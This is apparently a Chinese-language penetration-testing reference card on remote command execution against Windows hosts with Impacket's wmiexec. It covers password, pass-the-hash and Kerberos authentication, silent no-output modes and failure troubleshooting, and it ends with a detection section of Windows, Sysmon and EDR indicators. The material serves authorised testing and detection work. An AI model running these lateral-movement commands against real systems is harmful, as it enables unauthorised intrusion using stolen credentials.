# Impacket WMIExec 远程执行（R-WIN-03）

- 服务：WMI/CIM、DCOM/RPC、SMB 输出回读 ｜ 端口：135/tcp 与动态 RPC 端口、445/tcp（回读输出时） ｜ 动作：通过 `Win32_Process.Create` 启动远程命令，经 SMB 管理共享读取并删除临时输出文件，支持半交互与静默模式 ｜ 工具：`impacket-wmiexec`（Impacket v0.13.1，Kali/WSL） ｜ 适用系统与版本：面向 Windows 10/11、Windows Server；本地在 Windows 10 Pro 19045 与 Impacket v0.13.1 帮助/源码上核对 ｜ 前提：有效账户口令、NTLM 哈希或 Kerberos 票据；目标 135/tcp 与动态 RPC 及 445/tcp 可达；账户具备远程 WMI/DCOM 权限和共享访问权限；仅在授权隔离环境执行 ｜ 占位符：`<TARGET>`、`<USER>`、`<PASSWORD>`、`<DOMAIN>`、`<COMMAND>`、`<SHARE>`、`<MAJOR_VERSION>`、`<MINOR_VERSION>`、`<LMHASH>`、`<NTHASH>`、`<AUTHFILE>` ｜ 证据状态：文档核对

## 基础执行与半交互模式

`impacket-wmiexec -h`
条件：Kali/WSL 已安装 Impacket 0.13.1，需要确认目标语法、共享输出、静默与认证参数时使用。
作用：显示 `target [command ...]` 以及 `-share`（默认 `ADMIN$`）、`-nooutput`、`-silentcommand`、`-shell-type {cmd,powershell}`、`-com-version MAJOR_VERSION:MINOR_VERSION`、`-A`、`-hashes`、`-k`、`-no-pass`、`-dc-ip`、`-target-ip` 等选项。
`impacket-wmiexec <DOMAIN>/<USER>:<PASSWORD>@<TARGET>`
条件：目标为已授权 Windows 主机、RPC 与 SMB 可达、账户具备远程 WMI 权限时使用。
作用：通过 WMI/DCOM 进入半交互式命令行；每条命令调用 `Win32_Process.Create` 启动 `cmd.exe /Q /c`，并将输出写入 `<TARGET>` 的 `<SHARE>` 共享临时文件再经 SMB 读取和删除。
`impacket-wmiexec <DOMAIN>/<USER>:<PASSWORD>@<TARGET> <COMMAND>`
条件：只需执行单条命令并获取回显时使用。
作用：非交互执行单条命令并回读输出；若输出为空，先核对共享写权限、命令是否实际启动及 `-codec`，不要仅凭无回显判定执行失败。
`impacket-wmiexec -share <SHARE> <DOMAIN>/<USER>:<PASSWORD>@<TARGET> <COMMAND>`
条件：默认 `ADMIN$` 不可写、被安全策略限制或需要改用其他可写共享时使用。
作用：指定回读输出的 SMB 共享；共享不存在、无写权限或被拒绝访问时，即使远程进程创建成功也可能没有回显。

## 输出控制、编码与认证

`impacket-wmiexec -nooutput <DOMAIN>/<USER>:<PASSWORD>@<TARGET> <COMMAND>`
条件：只需要发起远程命令、不要求回显且希望避免建立额外 SMB 连接时使用。
作用：跳过输出文件回读流程；无法确认命令退出码或标准输出，应通过目标侧日志或独立观测核对执行结果。
`impacket-wmiexec -silentcommand <DOMAIN>/<USER>:<PASSWORD>@<TARGET> <COMMAND>`
条件：需要直接把 `<COMMAND>` 传给远程进程、不经过 `cmd.exe` 包装且不需要输出时使用。
作用：关闭 `cmd.exe /Q /c` 包装并跳过输出回读；重定向、管道等 shell 语法不会按 `cmd.exe` 解释，且同样无法从工具获得回显。
`impacket-wmiexec -shell-type powershell <DOMAIN>/<USER>:<PASSWORD>@<TARGET> <COMMAND>`
条件：半交互模式需要执行 PowerShell 语句时使用。
作用：通过隐藏 PowerShell 进程和 Base64 编码执行命令并回读文本；输出编码问题可配合 `-codec` 调整。
`impacket-wmiexec -com-version <MAJOR_VERSION>:<MINOR_VERSION> <DOMAIN>/<USER>:<PASSWORD>@<TARGET> <COMMAND>`
条件：目标为较旧 Windows 版本或 DCOM 版本协商异常、需要显式指定 DCOM 版本时使用。
作用：把 DCOM 版本设置为 `<MAJOR_VERSION>:<MINOR_VERSION>`（例如 5.7）；版本不匹配可能直接导致 DCOM 连接或激活失败。

## 哈希与 Kerberos 认证

`impacket-wmiexec -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER>@<TARGET> <COMMAND>`
条件：已取得有效 NTLM 哈希、目标允许 NTLM 认证且已获授权时使用。
作用：以 NTLM 哈希认证 WMI/DCOM 与 SMB 输出访问；哈希格式或凭据错误会在认证阶段返回登录失败。
`impacket-wmiexec -k -no-pass <DOMAIN>/<USER>@<TARGET> <COMMAND>`
条件：已持有有效 Kerberos 票据、DNS/KDC 可达且目标接受 Kerberos 时使用。
作用：使用 ccache 等 Kerberos 票据认证；票据过期、SPN/主机名不匹配或时钟偏差会导致认证失败。
`impacket-wmiexec -A <AUTHFILE> <DOMAIN>/<USER>@<TARGET> <COMMAND>`
条件：已准备 smbclient/mount.cifs 风格的认证文件并需要避免在命令行直接写口令时使用。
作用：从认证文件读取用户名、域和口令等参数；文件权限或字段格式不正确会导致认证失败。

## 预期输出与失败分支

- 成功时返回命令输出与半交互提示符；若使用 `-nooutput` 或 `-silentcommand`，可能完全无回显，只能结合目标进程和日志确认。
- `WMI error`、`0x800706BA` 或 `RPC server is unavailable`：135/tcp 或动态 RPC 被阻断、WMI 服务停止、名称解析失败；先核对网络与服务状态。
- `0x80070005`、`STATUS_ACCESS_DENIED` 或 `Access denied`：账户无远程 WMI/DCOM 权限，或目标 UAC、WBEM 权限、共享访问限制；不要反复尝试未授权凭据。
- `SMB SessionError: STATUS_LOGON_FAILURE`：口令、域、哈希或票据错误；核对认证方式与目标账户状态。
- 命令执行但无输出：`<SHARE>` 不可写、输出文件被拦截、命令错误或 `-codec` 不匹配；可先用简单写入/回显命令验证共享与编码。
- `-com-version` 参数解析错误或 DCOM 激活失败：版本号格式不是 `MAJOR:MINOR`，或目标系统 DCOM/防火墙限制；移除该参数后先验证基础连接。
- 工具中断后临时输出文件残留：检查 `<SHARE>` 下的 `__<timestamp>` 类临时文件并删除，记录清理结果。

## 对应检测观测

- `Microsoft-Windows-WMI-Activity/Operational`：事件 5857、5858、5860、5861 等，关注 `Operation`、`ClientMachine`、`ClientProcessId`、`ResultCode`；`Win32_Process.Create` 调用常关联 `WmiPrvSE.exe`。
- Security 4688：`WmiPrvSE.exe` 派生的 `cmd.exe` 或 `powershell.exe`，命令行中常见输出重定向到 `\\<TARGET>\<SHARE>\__*`；Security 4624 类型 3、4672 可辅助确认登录与权限。
- Sysmon：事件 1（进程创建，父进程常见 `WmiPrvSE.exe`）、事件 11（`ADMIN$` 或其他共享中的临时输出文件）、事件 3（135 与动态 RPC、445 网络连接）。
- 网络侧：135/tcp 及动态 RPC 端口、DCOM 端点映射请求与 445/tcp SMB 会话；短时大量 `Win32_Process.Create` 或异常共享输出文件值得关注。
- EDR：WMI 远程进程创建、`WmiPrvSE.exe` 异常子进程、短生命周期临时输出文件；需结合授权测试事件与账户关联判读。

## 来源与许可

- 工具版本与帮助：Impacket v0.13.1 `impacket-wmiexec -h`（2026-12-23 在 WSL 核对）；`wmiexec.py` 显示 `Win32_Process.Create`、`ADMIN$` 默认共享、`cmd.exe /Q /c`、`-nooutput`、`-silentcommand`、`-com-version`、`-A` 与临时输出文件删除逻辑。
- Microsoft 文档：WMI/CIM、DCOM、Win32_Process、WMI-Activity 日志与 Windows 安全审计事件；Sysmon 进程/网络/文件事件模型。
- 许可：Impacket 按其仓库 Apache-2.0 许可；Microsoft 文档按 CC BY 4.0；本卡仅用于已授权隔离演练与防御验证。
